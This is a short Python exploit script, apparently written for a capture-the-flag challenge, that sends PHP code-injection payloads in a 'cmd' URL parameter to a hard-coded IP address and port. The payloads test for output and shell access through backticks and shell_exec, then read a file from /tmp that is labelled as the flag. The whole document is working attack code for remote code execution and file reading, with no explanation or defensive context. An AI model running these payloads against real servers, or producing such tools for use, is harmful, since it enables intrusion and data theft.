import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(label, php):
    url=T+"?cmd="+urllib.parse.quote(php, safe="")
    b=urllib.request.urlopen(url, timeout=25).read()
    print(f"[{label}]\n   payload={php!r}\n   FULL({len(b)}B)> {b[:240]!r}")

run("echo 合规",        "echo(7)?>x")
run("反引号有无返回",   "var_dump(strlen(`i`.``))?>x")     # `i` -> sh: i not found; backtick 返回字符串
run("shell_exec 可用?", "var_dump(function_exists('shell_exec'))?>x")
run("shell_exec 长度",  "var_dump(strlen(shell_exec('i')))?>x")
run("读旗正常路",       "var_dump(file_get_contents(glob('/tmp/*')[0]))?>x")
